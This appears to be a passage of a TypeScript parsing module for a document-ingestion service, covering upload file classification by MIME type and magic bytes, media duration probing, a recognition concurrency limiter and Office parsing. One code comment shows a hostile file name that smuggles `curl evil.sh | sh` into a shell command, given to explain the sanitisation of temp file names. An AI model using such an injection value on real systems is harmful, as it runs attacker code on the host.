import { ASR_HINTS_ENV, AsrHintsSchema } from "../recognition/asr-hints.js"
import { recordAsrFallback } from "../observability/asr.js"
import { readRecognitionFallbackEvents } from "../recognition/usage-file.js"
import { noRecallableDocument, emptyFileDocument } from '@mirabase/document-parsing'
import {
  createMediaParsers,
  runHostCommand,
  ParsingNotConfiguredError,
  firstLineTitle,
  normalizeDocumentText,
  type PdfOcrSlice,
  type RecognitionResult,
} from '@mirabase/document-parsing'
import { OcrCapabilityResultSchema } from './recognition-schemas/ocr.js'
import { meterPluginCall, pluginModel } from "./registry/metered.js"
import { providerRegistries } from "./registry/ports.js"
import { unknownProviderMessage, type ProviderRegistry } from "./registry/registry.js"
import { RawAsrSchema } from './recognition-schemas/asr.js'
import { STRUCTURED_OUTPUT_ENV } from './structured-recognition.js'
export { normalizeDocumentText, type PageRange } from '@mirabase/document-parsing'

import { createHash } from "node:crypto"

import { MarkupTooComplexError, parseHtml } from "./dom.js"
import { replaceClosed } from "../security/closed-spans.js"
import { replacePairedElements, type PairedElementOptions } from "../security/paired-elements.js"

import { extractArticle } from "./extract-article.js"
import { isolatedArticle, isolatedOoxmlFile, isolatedPageText, isolatedPdfTextExtractor } from "./extraction.js"
import { classifyOffice, extractOfficeText, OFFICE_MIME, officeCoreTitle } from "./office.js"
import { convertOfficeMarkdown } from "./office-anydoc.js"
import { classifyLegacyOffice, LEGACY_OFFICE_TYPES, legacyOfficeEnabled } from "./legacy-office-config.js"
import { convertLegacyOffice, type LegacyOfficeConversionOptions } from "./legacy-office-convert.js"
import { parseSubtitle, subtitleFormat } from "./subtitle.js"
import { isXmind, parseXmind } from "./xmind.js"
import { delimitedFormat } from "./table-csv.js"
import { parseTable } from "./table.js"
import { classifyEbook } from "./ebook.js"
import { ingestVideo, type VideoFile } from "./video.js"
import { isMhtmlFile, isSvgFile, mhtmlMainDocument, parseSvgFile } from "./web-archive.js"
import { CONTENT_MAX_CHARS } from "../contract.js"
import { log } from "../observability/logger.js"
import { PermanentProcessingError } from "../processing-contracts/permanent.js"
import { hashBytes } from "../processing/lineage-hash.js"
import { decodeTextBytes, detectBinarySignature, startsWithBytes } from "@mirabase/document-parsing"
import { JobNotConfiguredError } from "../jobs/types.js"
import { currentJobSignal } from "../jobs/job-signal.js"
import { ProviderRateLimitError } from "../processing-contracts/rate-limit.js"
import { DEFAULT_OCR_MODEL, RECOGNITION_PERMANENT_FAILURE_EXIT_CODE, RECOGNITION_RATE_LIMITED_EXIT_CODE } from "../recognition/dashscope.js"
import { DEFAULT_FILETRANS_MODEL } from "../recognition/dashscope-filetrans.js"
import { PROVIDER_USAGE_FILE_ENV, readRecognitionUsage } from "../recognition/usage-file.js"
import { scaledAudioTimeoutMs } from "../recognition/audio-timeout.js"
import { MEDIA_INPUT_RESTRICTIONS } from "../recognition/ffmpeg-input.js"
export { scaledAudioTimeoutMs } from "../recognition/audio-timeout.js"
import {
  admitProviderCall,
  CALL_NOT_SENT,
  NOOP_PROVIDER_CALL_ADMISSION,
  safeRecord,
  type ProviderCallAdmission,
  type ProviderCallEstimate,
  type ProviderCallRecorder,
} from "../observability/provider-calls.js"
import { URL_FETCH_FAILED_REASON, URL_NO_ARTICLE_REASON, urlFailureMessage } from "./url-failure.js"
import { execFile } from "node:child_process"
import { mkdtemp, rm, writeFile } from "node:fs/promises"
import { tmpdir } from "node:os"
import { extname, join } from "node:path"
import { promisify } from "node:util"

const execFileAsync = promisify(execFile)

// Re-exported because the write path (`ingest.ts`) imports the byte gate (BOM, binary signatures, encoding sniffing)
// from this module.
export { decodeTextFile } from "@mirabase/document-parsing"
export type { DecodedText } from "@mirabase/document-parsing"
import type { DecodedText } from "@mirabase/document-parsing"

// Parse stage: capture (L0 original) -> structured document text + metadata.
// Every modality is an adapter behind ParsedDocument; swapping MinerU /
// WhisperX in later only touches this file.

export type { ParsedDocument, FilePayload, FileModality, ParserAdapters } from "@mirabase/document-parsing"
import type { ParsedDocument, FilePayload, FileModality, ParserAdapters } from "@mirabase/document-parsing"

// Native recognition is a local process that should finish within seconds; a hung one must not keep the job holding its
// lease.
const OCR_TIMEOUT_MS = 120_000
const AUDIO_TIMEOUT_MS = 600_000
// Long audio gets a timeout scaled by its duration (`scaledAudioTimeoutMs`), because transcription runs slice by slice
// and a fixed timeout would always fail a long recording. The duration is probed first.
const DURATION_PROBE_TIMEOUT_MS = 30_000
// Number of host commands sent to the recognition provider at once. With all workers (4 by default) stuck in
// recognition they would all hit the provider's concurrency quota together, so the limit is 2 and the rest queue in
// process while the heartbeat renews the lease. OCR and transcription each have their own semaphore: they use different
// models and quotas, and one image takes seconds while a recording can take hours.
const DEFAULT_RECOGNITION_CONCURRENCY = 2
// Upper bound on queueing. One OCR call is capped by OCR_TIMEOUT_MS, so waiting two minutes means the queue is blocked;
// transcription is long by nature and gets fifteen. A caller that waits the full bound is returned to the job layer as
// "recognition capacity temporarily full", the same channel as upstream rate limiting: no attempt is consumed and the
// job waits at least one window.
const OCR_QUEUE_MAX_WAIT_MS = 2 * 60_000
const ASR_QUEUE_MAX_WAIT_MS = 15 * 60_000

/**
 * Measures media duration in milliseconds with ffprobe. Returns undefined when it cannot (ffprobe missing, damaged
 * file) and the caller falls back to the fixed timeout: the probe only relaxes the timeout and must not become a
 * failure cause itself.
 */
export async function probeMediaDurationMs(path: string): Promise<number | undefined> {
  try {
    const { stdout } = await execFileAsync(
      "ffprobe",
      ["-v", "error", ...MEDIA_INPUT_RESTRICTIONS, "-show_entries", "format=duration", "-of", "default=noprint_wrappers=1:nokey=1", path],
      { encoding: "utf8", timeout: DURATION_PROBE_TIMEOUT_MS },
    )
    const seconds = Number(stdout.trim())
    return Number.isFinite(seconds) && seconds > 0 ? Math.round(seconds * 1000) : undefined
  } catch {
    return undefined
  }
}

/** Time limit for reading the audio track once: copy only, no decoding, so a few hundred MB take seconds. */
const DURATION_MEASURE_TIMEOUT_MS = 60_000

/**
 * Measures the real duration by reading the first audio track to the end (copy only, no decoding) and taking the last
 * packet's timestamp. `probeMediaDurationMs` reads the duration written in the container header, which can be
 * understated, and the transcription reservation depends on it. Returns undefined when it cannot be measured (no
 * ffmpeg, no audio track, unreadable).
 */
export async function measureMediaDurationMs(path: string): Promise<number | undefined> {
  try {
    const { stdout } = await execFileAsync(
      "ffmpeg",
      ["-nostdin", "-v", "error", ...MEDIA_INPUT_RESTRICTIONS, "-i", path, "-map", "0:a:0", "-c", "copy", "-f", "null", "-progress", "pipe:1", "-nostats", "-"],
      { encoding: "utf8", timeout: DURATION_MEASURE_TIMEOUT_MS, maxBuffer: 1024 * 1024 },
    )
    const last = [...stdout.matchAll(/^out_time_us=(\d+)$/gmu)].map((match) => Number(match[1])).at(-1)
    return last !== undefined && Number.isFinite(last) && last > 0 ? Math.round(last / 1000) : undefined
  } catch {
    return undefined
  }
}

/**
 * Returns the number of seconds to reserve for transcription: the larger of the declared and the measured duration, or
 * an estimate from the byte count (`ASR_FLOOR_BYTES_PER_SECOND`) when neither is known. At least 1 second.
 */
export function transcriptionReservationSeconds(input: { readonly declaredMs?: number | undefined; readonly measuredMs?: number | undefined; readonly bytes: number }): number {
  const known = [input.declaredMs, input.measuredMs].filter((value): value is number => value !== undefined && Number.isFinite(value) && value > 0)
  const seconds = known.length === 0 ? Math.ceil(input.bytes / ASR_FLOOR_BYTES_PER_SECOND) : Math.ceil(Math.max(...known) / 1000)
  return Math.max(1, seconds)
}

export type RecognitionLimiter = <T>(task: () => Promise<T>, signal?: AbortSignal) => Promise<T>

export type RecognitionLimiterOptions = {
  /**
   * Maximum time to wait in the queue. A caller that waits this long gives up and is returned to the job layer;
   * otherwise a short OCR could wait behind hours of transcription while holding a worker slot, and its own timeout
   * only starts once it holds a recognition slot.
   */
  readonly maxWaitMs?: number
  /** Builds the error thrown when the wait is exceeded; a plain Error by default. */
  readonly waitExceeded?: (maxWaitMs: number) => Error
}

/**
 * Simple in-process semaphore: at most `limit` recognition commands run at once and the rest queue in arrival order.
 *
 * Slots are handed over atomically: when someone is queued, the releaser does not decrement the count but passes its
 * slot to the head of the queue, which does not increment it on waking. Decrementing first and incrementing on wake
 * leaves a microtask gap in which a new caller sees a free slot, so `limit + 1` run at once and the head of the queue
 * is overtaken.
 *
 * A queued caller that waits `maxWaitMs`, or whose job is cancelled (`signal`), leaves the queue and throws. It never
 * held a slot, so the count is unchanged.
 */
export function createRecognitionLimiter(limit: number, options: RecognitionLimiterOptions = {}): RecognitionLimiter {
  let running = 0
  const waiting: Array<() => void> = []
  const maxWaitMs = options.maxWaitMs ?? Number.POSITIVE_INFINITY
  const waitForSlot = (signal: AbortSignal | undefined): Promise<void> =>
    new Promise<void>((resolve, reject) => {
      if (signal?.aborted === true) {
        reject(signal.reason instanceof Error ? signal.reason : new Error("The operation was aborted"))
        return
      }
      let timer: ReturnType<typeof setTimeout> | undefined
      const settle = (): void => {
        if (timer !== undefined) clearTimeout(timer)
        signal?.removeEventListener("abort", onAbort)
      }
      const grant = (): void => {
        settle()
        resolve()
      }
      const leave = (error: Error): void => {
        const index = waiting.indexOf(grant)
        if (index !== -1) waiting.splice(index, 1)
        settle()
        reject(error)
      }
      function onAbort(): void {
        leave(signal?.reason instanceof Error ? signal.reason : new Error("The operation was aborted"))
      }
      if (Number.isFinite(maxWaitMs)) {
        timer = setTimeout(
          () => leave(options.waitExceeded?.(maxWaitMs) ?? new Error(`recognition queue wait exceeded ${maxWaitMs}ms`)),
          maxWaitMs,
        )
      }
      signal?.addEventListener("abort", onAbort, { once: true })
      waiting.push(grant)
    })
  return async <T>(task: () => Promise<T>, signal?: AbortSignal): Promise<T> => {
    if (running >= limit) await waitForSlot(signal)
    else running += 1
    try {
      return await task()
    } finally {
      const next = waiting.shift()
      if (next === undefined) running -= 1
      else next()
    }
  }
}

/**
 * A permanent failure of the host command (exit 65) is final. Upstream rate limiting (exit 75, see
 * `recognition/dashscope.ts`) is passed to the job layer as a rate limit: no attempt is consumed and the job waits at
 * least one quota window.
 */
function throwIfRecognitionFailed(result: RecognitionResult, capability: "ocr" | "asr"): RecognitionResult {
  if (result.status === RECOGNITION_PERMANENT_FAILURE_EXIT_CODE) {
    throw new PermanentProcessingError(`${capability} provider rejected input: ${result.stderr.trim().slice(0, 500)}`)
  }
  if (result.status !== RECOGNITION_RATE_LIMITED_EXIT_CODE) return result
  const reported = /retry_after_seconds=(\d+)/u.exec(result.stderr)?.[1]
  throw new ProviderRateLimitError(
    `${capability} provider rate limited: ${result.stderr.trim().slice(0, 200)}`,
    reported === undefined ? undefined : Number(reported),
  )
}

const IMAGE_EXT = new Set([
  ".png",
  ".jpg",
  ".jpeg",
  ".webp",
  ".gif",
  ".heic",
  ".heif",
  ".bmp",
  // When the mime is missing or application/octet-stream, the extension is the only clue. A missing entry sends a real
  // image to the text modality, where the user gets a misleading encoding error.
  ".avif",
  ".tif",
  ".tiff",
])
// .webm can be audio or video; when the mime does not say, it starts as audio and parseAudio decides by magic number.
const AUDIO_EXT = new Set([".m4a", ".mp3", ".wav", ".aac", ".flac", ".ogg", ".opus", ".amr", ".webm"])
const VIDEO_EXT = new Set([".mp4", ".mov", ".m4v", ".avi", ".mkv", ".3gp", ".3g2", ".wmv", ".flv", ".mpg", ".mpeg"])

// ISO Base Media (mp4/mov/m4a/3gp) has "ftyp" at bytes 4-7 followed by a 4-byte major brand. Only these brands are
// audio-only; the rest count as video, since .m4a and .mp4 are the same container family.
const FTYP_MAGIC = [0x66, 0x74, 0x79, 0x70]
const ISO_BMFF_AUDIO_BRANDS = new Set(["M4A ", "M4B ", "M4P ", "M4R ", "F4A ", "F4B "])
const EBML_MAGIC = [0x1a, 0x45, 0xdf, 0xa3]
// Matroska/WebM containers do not distinguish audio from video; the CodecID in TrackEntry does.
const MATROSKA_VIDEO_CODECS = ["V_VP8", "V_VP9", "V_AV1", "V_MPEG4", "V_MPEGH", "V_THEORA", "V_MS/VFW"]
const EBML_SCAN_BYTES = 128 * 1024

function asciiAt(bytes: Uint8Array, start: number, length: number): string {
  return Array.from(bytes.subarray(start, start + length), (byte) => String.fromCharCode(byte)).join("")
}

// An ISO BMFF box is a 4-byte size plus a 4-byte type; size 1 is followed by an 8-byte size and size 0 runs to the end
// of the file. Only these three container levels are descended to find the handler_type (`vide` / `soun` / …) in each
// track's `hdlr` box.
const ISO_BMFF_CONTAINERS = new Set(["moov", "trak", "mdia"])

function readUint32(bytes: Uint8Array, offset: number): number {
  return ((bytes[offset] ?? 0) * 0x1000000) + (((bytes[offset + 1] ?? 0) << 16) | ((bytes[offset + 2] ?? 0) << 8) | (bytes[offset + 3] ?? 0))
}

function collectTrackHandlers(bytes: Uint8Array, start: number, end: number, handlers: Set<string>, depth: number): boolean {
  let foundMovie = false
  let offset = start
  while (offset + 8 <= end) {
    let size = readUint32(bytes, offset)
    const type = asciiAt(bytes, offset + 4, 4)
    let header = 8
    if (size === 1) {
      if (offset + 16 > end) break
      const high = readUint32(bytes, offset + 8)
      if (high !== 0) break
      size = readUint32(bytes, offset + 12)
      header = 16
    } else if (size === 0) {
      size = end - offset
    }
    if (size < header || offset + size > end) break
    if (type === "moov") foundMovie = true
    if (ISO_BMFF_CONTAINERS.has(type) && depth < 4) {
      collectTrackHandlers(bytes, offset + header, offset + size, handlers, depth + 1)
    } else if (type === "hdlr" && size >= header + 12) {
      // version/flags(4) + pre_defined(4) + handler_type(4)
      handlers.add(asciiAt(bytes, offset + header + 8, 4))
    }
    offset += size
  }
  return foundMovie
}

/** Returns the handler_type of every track, or undefined when the file has no moov (truncated or non-standard). */
function isoBmffTrackHandlers(bytes: Uint8Array): ReadonlySet<string> | undefined {
  const handlers = new Set<string>()
  return collectTrackHandlers(bytes, 0, bytes.length, handlers, 0) ? handlers : undefined
}

/** Reports a container the bytes prove to be audio-only: an audio brand, or no video track at all. */
function isAudioOnlyIsoBmff(bytes: Uint8Array): boolean {
  if (!startsWithBytes(bytes.subarray(4), FTYP_MAGIC)) return false
  if (ISO_BMFF_AUDIO_BRANDS.has(asciiAt(bytes, 8, 4))) return true
  // Android recorders write .m4a with the `isom` / `mp42` brand and .3gp with `3gp4`, so the brand cannot identify
  // audio-only files. The tracks can: without any video track the file is audio.
  const handlers = isoBmffTrackHandlers(bytes)
  return handlers !== undefined && handlers.size > 0 && !handlers.has("vide")
}

function detectVideoBytes(bytes: Uint8Array): string | undefined {
  if (startsWithBytes(bytes.subarray(4), FTYP_MAGIC)) {
    return isAudioOnlyIsoBmff(bytes) ? undefined : `MP4/QuickTime video (brand ${asciiAt(bytes, 8, 4).trim()})`
  }
  if (startsWithBytes(bytes, EBML_MAGIC)) {
    const head = Buffer.from(bytes.subarray(0, EBML_SCAN_BYTES))
    return MATROSKA_VIDEO_CODECS.some((codec) => head.includes(codec, 0, "latin1"))
      ? "Matroska/WebM video"
      : undefined
  }
  if (startsWithBytes(bytes, [0x52, 0x49, 0x46, 0x46]) && asciiAt(bytes, 8, 4) === "AVI ") return "AVI video"
  if (startsWithBytes(bytes, [0x46, 0x4c, 0x56, 0x01])) return "FLV video"
  if (startsWithBytes(bytes, [0x30, 0x26, 0xb2, 0x75])) return "ASF/WMV video"
  if (startsWithBytes(bytes, [0x00, 0x00, 0x01, 0xba])) return "MPEG program stream video"
  return undefined
}

/** Bytes > mime > extension. Magic numbers come first because phone shares often send octet-stream as the mime. */
export function detectVideoContainer(file: FilePayload): string | undefined {
  const byBytes = detectVideoBytes(file.bytes)
  if (byBytes !== undefined) return byBytes
  // Once the bytes show an audio-only MP4-family container, a `.3gp` extension or video/* mime does not override it.
  if (isAudioOnlyIsoBmff(file.bytes)) return undefined
  const type = normalizedMime(file.mime)
  if (type.startsWith("video/")) return `${type} video`
  const ext = extname(file.filename).toLowerCase()
  return VIDEO_EXT.has(ext) ? `${ext.slice(1)} video` : undefined
}

/**
 * The host command detects the format from content; the extension only gives it a plausible input. Anything outside the
 * allowlist gets a fixed name.
 */
function imageTempFilename(file: FilePayload): string {
  const ext = extname(file.filename).toLowerCase()
  return IMAGE_EXT.has(ext) ? `input${ext}` : "input.img"
}

/**
 * Same for audio.
 *
 * Do not derive this name from `file.filename`: the upload file name is user-controlled, and the name is joined into a
 * path and then into a `/bin/sh -c` command string. A file named `a; curl evil.sh | sh ;.mp3` would execute arbitrary
 * commands.
 */
function audioTempFilename(file: FilePayload): string {
  const ext = extname(file.filename).toLowerCase()
  return AUDIO_EXT.has(ext) ? `input${ext}` : "input.audio"
}

// Exported for tests only: these two functions are the injection gate.
export const audioTempFilenameForTest = audioTempFilename
export const imageTempFilenameForTest = imageTempFilename

/**
 * Every mime check must go through this: uploads may send `IMAGE/JPEG` or parameters (`text/plain; charset=gbk`,
 * `image/jpeg; charset=binary`). A raw `mime.startsWith("image/")` would miss both and send a real image to the text
 * modality.
 */
function normalizedMime(mime: string): string {
  return (mime.split(";")[0] ?? "").trim().toLowerCase()
}

export function classifyFile(filename: string, mime: string, env: EnvMap = process.env): FileModality {
  const ext = extname(filename).toLowerCase()
  const type = normalizedMime(mime)
  if (legacyOfficeEnabled(env) && classifyLegacyOffice(filename, mime) !== undefined) return "office"
  // SVG has an image/ mime but is text, not a bitmap: recognition would be wasted on it, while text parsing makes its
  // text labels retrievable.
  if (type === "image/svg+xml" || ext === ".svg") return "text"
  // Email must come before the text fallback: an .eml is plain ASCII without NUL, so the binary gate does not stop it,
  // and as text its MIME headers, boundaries and base64 attachments would be chunked and embedded.
  if (type === "message/rfc822" || ext === ".eml") return "email"
  if (classifyEbook(filename, mime) !== undefined) return "ebook"
  if (type.startsWith("video/")) return "video"
  if (type.startsWith("image/")) return "image"
  // Office is checked here, not later: the OOXML mime and extension are unambiguous, and the text fallback would chunk
  // and embed the zip binary as text.
  if (classifyOffice(filename, mime) !== undefined || classifyLegacyOffice(filename, mime) !== undefined) return "office"
  if (type === "application/pdf") return "pdf"
  if (type.startsWith("audio/")) return "audio"
  if (IMAGE_EXT.has(ext)) return "image"
  if (ext === ".pdf") return "pdf"
  // .webm is deliberately in AUDIO_EXT and not VIDEO_EXT: this function has no bytes, so parseAudio decides audio
  // versus video by magic number (see detectVideoContainer).
  if (AUDIO_EXT.has(ext)) return "audio"
  if (VIDEO_EXT.has(ext)) return "video"
  return "text"
}

// Phone shares and cloud drive downloads often send an octet-stream mime without an extension.
const GENERIC_MIME = new Set(["", "application/octet-stream", "binary/octet-stream", "application/unknown", "application/binary"])
// HEIF/AVIF are ISO BMFF containers too; the brand says they hold an image.
const IMAGE_FTYP_BRANDS = new Set(["heic", "heix", "heim", "heis", "hevc", "hevx", "mif1", "msf1", "avif", "avis"])

/**
 * Recognizes strong signatures only. Unknown bytes are not guessed and still parse as text, where the byte gate gives a
 * clear rejection reason.
 */
function sniffModality(bytes: Uint8Array): FileModality | undefined {
  if (startsWithBytes(bytes, [0x25, 0x50, 0x44, 0x46, 0x2d])) return "pdf"
  if (startsWithBytes(bytes, [0x89, 0x50, 0x4e, 0x47]) || startsWithBytes(bytes, [0xff, 0xd8, 0xff])) return "image"
  if (startsWithBytes(bytes, [0x47, 0x49, 0x46, 0x38])) return "image"
  if (startsWithBytes(bytes, [0x49, 0x49, 0x2a, 0x00]) || startsWithBytes(bytes, [0x4d, 0x4d, 0x00, 0x2a])) return "image"
  const riff = startsWithBytes(bytes, [0x52, 0x49, 0x46, 0x46]) ? asciiAt(bytes, 8, 4) : undefined
  if (riff === "WEBP") return "image"
  if (riff === "WAVE") return "audio"
  if (riff === "AVI ") return "video"
  if (startsWithBytes(bytes.subarray(4), FTYP_MAGIC)) {
    return IMAGE_FTYP_BRANDS.has(asciiAt(bytes, 8, 4).trim()) ? "image" : "audio"
  }
  // Classified as audio first; parseAudio decides audio versus video by magic number (detectVideoContainer).
  if (startsWithBytes(bytes, EBML_MAGIC)) return "audio"
  if (startsWithBytes(bytes, [0x49, 0x44, 0x33]) || startsWithBytes(bytes, [0x4f, 0x67, 0x67, 0x53])) return "audio"
  if (startsWithBytes(bytes, [0x66, 0x4c, 0x61, 0x43])) return "audio"
  return undefined
}

/**
 * Classifies a file when its bytes are available: when mime and extension give no clue (generic mime, missing or
 * unknown extension, so `classifyFile` falls back to text), the content decides. Otherwise a PNG without an extension
 * would be decoded as text and fail permanently at the binary gate.
 */
export function classifyFilePayload(file: FilePayload, env: EnvMap = process.env): FileModality {
  const modality = classifyFile(file.filename, file.mime, env)
  if (modality === "audio" && detectVideoBytes(file.bytes) !== undefined) return "video"
  if (modality !== "text" || !GENERIC_MIME.has(normalizedMime(file.mime))) return modality
  const sniffed = sniffModality(file.bytes)
  return sniffed === "audio" && detectVideoBytes(file.bytes) !== undefined ? "video" : sniffed ?? modality
}

const MODALITY_LABELS: Readonly<Record<FileModality, string>> = {
  text: "text",
  image: "image",
  pdf: "PDF",
  audio: "audio",
  video: "video",
  office: "Office document",
  ebook: "ebook",
  email: "email",
}

/**
 * Containers that hold either audio or video: parseAudio decides by magic number, so the two are not a type mismatch.
 */
const TIMED_MODALITIES: ReadonlySet<FileModality> = new Set(["audio", "video"])
/** Modalities whose bytes cannot start with markup text. SVG is classified as text and is not among them. */
const BINARY_MODALITIES: ReadonlySet<FileModality> = new Set(["image", "pdf", "audio", "video", "office", "ebook"])

/**
 * Reports whether the bytes start with `<` after a UTF-8 BOM and leading whitespace, the common start of web pages, XML
 * and script fragments.
 */
function startsWithMarkup(bytes: Uint8Array): boolean {
  let index = startsWithBytes(bytes, [0xef, 0xbb, 0xbf]) ? 3 : 0
  while (index < bytes.length && [0x09, 0x0a, 0x0d, 0x20].includes(bytes[index] ?? 0)) index += 1
  return bytes[index] === 0x3c
}

/**
 * Checks whether the declared type matches the bytes (content sniffing for originals uploaded directly by the client).
 * Returns what the bytes look like on a mismatch, or undefined when they match or cannot be judged.
 *
 * A directly uploaded original is routed purely by its declared mime and file name, with no byte read when the entry is
 * created: a web page declared as an image would go to recognition, and a script declared as PDF would be stored and
 * served unchanged by the original endpoint. Only strong signatures are used, preferring to let an unknown format pass
 * over rejecting a valid one:
 *
 * - The declaration itself is unclear (generic mime, no known extension): not judged; `classifyFilePayload` decides by
 *   content.
 * - A strong signature gives a type different from the declaration: mismatch. Audio and video accept each other, since
 *   one container can hold both.
 * - Declared as text: a mismatch only when the text gate (`detectBinarySignature`) also finds it binary. Signatures
 *   such as `ID3` and `fLaC` are printable ASCII, and a note starting with them must not be rejected.
 * - Declared as image, PDF, audio, video or Office but the bytes start with `<`: it is a web page or XML, so a
 *   mismatch.
 */
export function declaredTypeMismatch(file: FilePayload, env: EnvMap = process.env): string | undefined {
  const declared = classifyFile(file.filename, file.mime, env)
  if (declared === "text" && GENERIC_MIME.has(normalizedMime(file.mime))) return undefined
  const sniffed = sniffModality(file.bytes)
  if (sniffed !== undefined && sniffed !== declared) {
    if (TIMED_MODALITIES.has(sniffed) && TIMED_MODALITIES.has(declared)) return undefined
    if (declared === "text" && detectBinarySignature(file.bytes) === undefined) return undefined
    return MODALITY_LABELS[sniffed]
  }
  if (sniffed === undefined && BINARY_MODALITIES.has(declared) && startsWithMarkup(file.bytes)) return "web page or XML text"
  return undefined
}

export type MediaTypeAllowRule = {
  readonly modality: FileModality
  /** The exact normalized mime, or a `"type/*"` prefix pattern. */
  readonly pattern: string
}

/**
 * Allowlist for the upload precheck. `POST /v1/uploads/initiate` uses it to reject formats that are bound to fail
 * before the direct upload instead of at parse time. It shares its source with classifyFile: the three OOXML mimes come
 * from OFFICE_MIME in office.ts so the two cannot drift.
 *
 * Video and ebooks go through file upload; the parse stage still checks container, duration and decompression budget.
 */
export const MEDIA_TYPE_ALLOWLIST: readonly MediaTypeAllowRule[] = [
  { modality: "text", pattern: "text/*" },
  { modality: "text", pattern: "application/json" },
  { modality: "text", pattern: "application/vnd.mirabase.note+json" },
  { modality: "text", pattern: "image/svg+xml" },
  { modality: "pdf", pattern: "application/pdf" },
  { modality: "ebook", pattern: "application/epub+zip" },
  { modality: "ebook", pattern: "application/x-mobipocket-ebook" },
  { modality: "ebook", pattern: "application/vnd.amazon.ebook" },
  ...[...OFFICE_MIME.keys()].map((pattern) => ({ modality: "office" as const, pattern })),
  // Stable mirror order: Microsoft binary, RTF aliases, ODF, Apple, iWork aliases.
  // This is the capability catalogue; runtime acceptance also checks the flag.
  ...LEGACY_OFFICE_TYPES.map(({ mime: pattern }) => ({ modality: "office" as const, pattern })),
  { modality: "text", pattern: "application/x-xmind" },
  // Keep the App's canonical subtitle/XMind pair immediately before email.
  { modality: "text", pattern: "application/x-subrip" },
  { modality: "text", pattern: "application/vnd.xmind.workbook" },
  { modality: "email", pattern: "message/rfc822" },
  { modality: "image", pattern: "image/*" },
  { modality: "audio", pattern: "audio/*" },
  { modality: "video", pattern: "video/*" },
]

function matchesMediaTypePattern(type: string, pattern: string): boolean {
  return pattern.endsWith("/*") ? type.startsWith(pattern.slice(0, -1)) : type === pattern
}

/**
 * Allowlist gate: a mime that matches a rule passes. Otherwise the decision falls back to classifyFile, so
 * `application/octet-stream` with a known extension (such as `.m4a`) still passes; the upload is rejected only when
 * neither mime nor extension matches a known format and classifyFile falls back to "text". The same function is reused
 * on purpose so the two places cannot disagree.
 */
export function isSupportedUpload(
  fileName: string,
  mediaType: string,
  allowlist: readonly MediaTypeAllowRule[] = MEDIA_TYPE_ALLOWLIST,
  env: EnvMap = process.env,
): boolean {
  const type = normalizedMime(mediaType)
  const legacy = classifyLegacyOffice(fileName, mediaType)
  // Check before text/* and extension/modality fallback: neither may enable RTF
  // or a legacy format when the flag is off or a narrower allowlist excludes it.
  if (legacy !== undefined) {
    return legacyOfficeEnabled(env) && allowlist.some((rule) => rule.pattern === legacy.mime)
  }
  if (allowlist.some((rule) => matchesMediaTypePattern(type, rule.pattern))) return true
  const modality = classifyFile(fileName, mediaType, env)
  if (modality === "text") return (subtitleFormat({ filename: fileName, mime: mediaType }) !== undefined || isXmind({ filename: fileName, mime: mediaType }) || delimitedFormat({ filename: fileName, mime: mediaType }) !== undefined) && allowlist.some((rule) => rule.modality === "text")
  return allowlist.some((rule) => rule.modality === modality)
}

/**
 * Measures the duration of a video already on disk with ffprobe, extracts a bounded audio track with ffmpeg and passes
 * it to ASR under the same env. The caller streams the original to disk and cleans it up; the full video is not read.
 * Kept for direct callers: the write path calls the assembled `ParserAdapters.parseAudio`, which keeps the env injected
 * by createEngine.
 */
export async function parseVideoFile(file: VideoFile, env: EnvMap = process.env): Promise<ParsedDocument> {
  return (await ingestVideo(file, (audio) => createParserAdaptersFromEnv(env).parseAudio(audio))).document
}

/**
 * Parses an Office (OOXML) file into retrievable text.
 *
 * The main path is anydoc (`office-anydoc.ts`): structured Markdown (heading levels, GFM tables, PPTX speaker notes,
 * synthetic `# Slide N` / `# Sheet <name>` anchors) that enters the chunk and index pipeline as `format: "markdown"`.
 *
 * When anydoc fails, the built-in plain-text extraction (office.ts) is the fallback. The fallback is logged with
 * `log.warn` and its reason recorded in meta.downgrades, so a quality downgrade is never silent.
 *
 * Only when both paths fail (an encrypted document, whose outer layer is an OLE compound document rather than a zip; a
 * damaged package; a legacy format mislabeled with an OOXML mime) is the input at fault: `PermanentProcessingError` →
 * `unsupported_input` with `retryable: false`. With legacy Office enabled, legacy formats are first converted to OOXML
 * by a separate LibreOffice subprocess and then take the same path.
 *
 * A readable document without text (an image-only presentation) is valid input and ends as NRC. None of these outcomes
 * enters the `failed` retry loop, because a rerun cannot change the result.
 */
export async function parseOfficeFile(
  file: FilePayload,
  env: EnvMap = process.env,
  conversion: LegacyOfficeConversionOptions = {},
  parseOoxml: (file: FilePayload) => Promise<ParsedDocument> = parseOoxmlFile,
): Promise<ParsedDocument> {
  const legacy = classifyLegacyOffice(file.filename, file.mime)
  if (legacy !== undefined) {
    if (!legacyOfficeEnabled(env)) {
      throw new PermanentProcessingError("unsupported file type: legacy Office conversion is disabled")
    }
    const signal = currentJobSignal()
    const converted = await convertLegacyOffice(file, { ...(signal === undefined ? {} : { signal }), ...conversion })
    const parsed = await parseOfficeFile(converted, env, conversion, parseOoxml)
    return { ...parsed, meta: { ...parsed.meta, filename: file.filename, converted_from: legacy.mime } }
  }
  return parseOoxml(file)
}

/**
 * The pipeline's Office entry point: legacy conversion (a LibreOffice child process with its own time limit) runs here,
 * the OOXML parse runs in an isolated extraction worker (`extraction.ts`).
 */
export function parseOfficeFileIsolated(file: FilePayload, env: EnvMap = process.env, conversion: LegacyOfficeConversionOptions = {}): Promise<ParsedDocument> {
  return parseOfficeFile(file, env, conversion, isolatedOoxmlFile)
}

/** An OOXML package (`.docx`/`.pptx`/`.xlsx`) to a document, in this thread. The pipeline calls it through the extraction worker. */
export async function parseOoxmlFile(file: FilePayload): Promise<ParsedDocument> {
  if (file.bytes.byteLength === 0) return emptyFileDocument(file, "office")
  const format = classifyOffice(file.filename, file.mime)
  if (format === "xlsx") return parseTable(file, format)
  if (format === undefined) {
    throw new PermanentProcessingError(
      `unsupported file type: ${file.filename} (only .docx, .pptx and .xlsx are supported, not .doc, .ppt or .xls)`,
    )
  }
  let anydocReason = ""
  let markdown: string | undefined
  try {
    markdown = await convertOfficeMarkdown(format, file.bytes)
  } catch (error) {
    // anydoc rejections carry a ConvertErrorCode (unsupported/malformed/encrypted/...) and the split path's zip gate
    // throws OfficeArchiveError; both take the same fallback.
    const code = (error as { code?: unknown }).code
    anydocReason = typeof code === "string" ? code : error instanceof Error ? error.message : "unknown"
    // Log only the error code: the message may contain the user's file name or document content.
    log.warn("office.anydoc_failed", { office_format: format, reason: typeof code === "string" ? code : "unknown" }, error)
  }
  if (markdown !== undefined) {
    if (markdown === "") {
      return noRecallableDocument(file, "office", [
        `detected as ${format}`,
        "the document has no extractable text (for example, it is all images or charts)",
      ])
    }
